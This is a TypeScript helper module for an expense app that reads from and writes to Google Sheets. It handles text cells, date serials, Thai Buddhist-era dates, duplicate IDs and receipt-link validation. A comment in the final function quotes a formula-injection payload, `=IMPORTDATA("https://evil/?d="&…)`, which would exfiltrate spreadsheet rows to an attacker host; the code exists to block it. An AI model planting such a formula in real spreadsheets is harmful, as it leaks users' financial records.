/**
 * Pure helpers for moving values in and out of the expense Google Sheet
 * safely. Kept free of googleapis so they're unit-testable and importable
 * anywhere.
 *
 * Why these exist — each one closes a way the Sheet was silently changing or
 * losing what people typed:
 *
 *  - Writes go through `USER_ENTERED` (so bill dates become real dates and
 *    amounts real numbers). For free text that means Sheets "helpfully"
 *    reinterprets it: document number "000123" became the number 123, and a
 *    supplier or description starting with "=" or "+" became a formula.
 *    `asTextCell` pins free text as literal text.
 *  - Reads used to return the *displayed* string. If anyone re-formatted the
 *    amount column ("#,##0.00") or the date column (dd/mm/yyyy), "1,250.00"
 *    parsed back as 1 and the bill date stopped matching "YYYY-MM-DD" — the
 *    petty-cash total and the duplicate check quietly broke. Rows are now
 *    read unformatted, and date serials are converted back here.
 */

/**
 * Marks a free-text value as literal text for a `USER_ENTERED` write. A
 * leading apostrophe is Sheets' own "treat as text" marker: it isn't shown in
 * the cell or returned by reads. Empty stays empty — "'" alone would turn a
 * blank cell into a non-blank one.
 */
export function asTextCell(value: string): string {
  return value === "" ? "" : `'${value}`;
}

/** Day 0 of the Sheets/Excel serial-date epoch. */
const SERIAL_EPOCH_MS = Date.UTC(1899, 11, 30);
const MS_PER_DAY = 86_400_000;

function pad(n: number): string {
  return String(n).padStart(2, "0");
}

/** Sheets date serial (e.g. 46360) → "YYYY-MM-DD". */
export function serialToIsoDate(serial: number): string {
  const d = new Date(SERIAL_EPOCH_MS + Math.floor(serial) * MS_PER_DAY);
  return `${d.getUTCFullYear()}-${pad(d.getUTCMonth() + 1)}-${pad(d.getUTCDate())}`;
}

/** Sheets date-time serial (e.g. 46360.5) → "YYYY-MM-DDTHH:mm:ss" (sheet-local, no zone). */
export function serialToIsoDateTime(serial: number): string {
  const d = new Date(SERIAL_EPOCH_MS + Math.round(serial * MS_PER_DAY));
  return (
    `${d.getUTCFullYear()}-${pad(d.getUTCMonth() + 1)}-${pad(d.getUTCDate())}` +
    `T${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}`
  );
}

/** A date cell read unformatted: a serial number for real dates, a string for text dates. */
export function readDateCell(value: unknown): string {
  if (typeof value === "number" && Number.isFinite(value)) return serialToIsoDate(value);
  return value === undefined || value === null ? "" : String(value);
}

/** Same as readDateCell, keeping the time of day (recorded/reviewed timestamps). */
export function readDateTimeCell(value: unknown): string {
  if (typeof value === "number" && Number.isFinite(value)) return serialToIsoDateTime(value);
  return value === undefined || value === null ? "" : String(value);
}

/**
 * An amount cell read unformatted. Numbers come back as numbers; a value
 * someone typed as text ("1,250.00") still parses correctly instead of
 * stopping at the comma.
 */
export function readAmountCell(value: unknown): number {
  if (typeof value === "number") return Number.isFinite(value) ? value : 0;
  const n = parseFloat(String(value ?? "").replace(/,/g, ""));
  return Number.isFinite(n) ? n : 0;
}

/**
 * Normalises a bill date to Gregorian "YYYY-MM-DD", or null when it isn't a
 * real calendar date. A Buddhist-era year (anything past 2400 — no Gregorian
 * bill is dated in the 25th century) is converted by subtracting 543: Thai
 * receipts print the พ.ศ. year, and a "2569-08-12" left as-is filed the row
 * into a bogus "3112-08" month tab that sorted above every real month.
 */
export function normalizeBillDate(value: unknown): string | null {
  if (typeof value !== "string") return null;
  const match = /^(\d{4})-(\d{2})-(\d{2})$/.exec(value.trim());
  if (!match) return null;
  let year = Number(match[1]);
  const month = Number(match[2]);
  const day = Number(match[3]);
  if (year > 2400) year -= 543;
  if (year < 2000 || year > 2100) return null;
  const d = new Date(Date.UTC(year, month - 1, day));
  if (d.getUTCFullYear() !== year || d.getUTCMonth() !== month - 1 || d.getUTCDate() !== day) return null;
  return `${year}-${pad(month)}-${pad(day)}`;
}

/** One "รหัสรายการ" cell somewhere in the spreadsheet. */
export interface IdCell {
  tab: string;
  row: number;
  id: string;
}

/** Highest numeric suffix among `${prefix}NNNNN` ids (0 when there are none). */
export function maxIdNumber(ids: Iterable<string>, prefix: string): number {
  const pattern = new RegExp(`^${prefix}(\\d+)$`);
  let max = 0;
  for (const id of ids) {
    const match = pattern.exec(id);
    if (match) max = Math.max(max, Number(match[1]));
  }
  return max;
}

export function formatExpenseId(prefix: string, n: number): string {
  return `${prefix}${String(n).padStart(5, "0")}`;
}

/** Deterministic position order, so two concurrent writers agree on who "came first". */
function cellOrder(a: IdCell, b: IdCell): number {
  if (a.tab !== b.tab) return a.tab < b.tab ? -1 : 1;
  return a.row - b.row;
}

/**
 * IDs are allocated as "highest existing + 1", which two saves running at
 * the same moment can both compute — and approve/cancel then find the
 * *first* row with that id, acting on the wrong expense. After writing,
 * the writer looks again: for each of `written` whose id also appears at an
 * earlier position, it must take a fresh id. The earliest holder keeps it.
 * Every writer applies the same rule to the same data, so they never both
 * keep a shared id. Returns the cells that need a new id (in position order).
 */
export function findIdsToReassign(allCells: IdCell[], written: IdCell[]): IdCell[] {
  const losers: IdCell[] = [];
  for (const mine of written) {
    const earlier = allCells.some(
      (other) => other.id === mine.id && !(other.tab === mine.tab && other.row === mine.row) && cellOrder(other, mine) < 0
    );
    if (earlier) losers.push(mine);
  }
  return losers.sort(cellOrder);
}

/**
 * Row numbers written by a `values.append`, from the `updatedRange` it
 * reports (e.g. "'2569-12 ธันวาคม'!A12:Z14" → [12, 13, 14]).
 */
export function rowsFromUpdatedRange(updatedRange: string): number[] {
  const match = /!([A-Z]+)(\d+)(?::([A-Z]+)(\d+))?$/.exec(updatedRange);
  if (!match) throw new Error(`unexpected updatedRange: ${updatedRange}`);
  const first = Number(match[2]);
  const last = match[4] ? Number(match[4]) : first;
  return Array.from({ length: last - first + 1 }, (_, i) => first + i);
}

/**
 * A receipt link the app itself would have produced: a Google Drive/Docs
 * https URL. The link column is written USER_ENTERED, so accepting anything
 * the client sent let `=IMPORTDATA("https://evil/?d="&…)` land as a live
 * formula that exfiltrates the month's rows.
 */
export function isDriveFileLink(value: string): boolean {
  return /^https:\/\/(drive|docs)\.google\.com\/[A-Za-z0-9/_\-?=&.%#]+$/.test(value) && value.length <= 500;
}
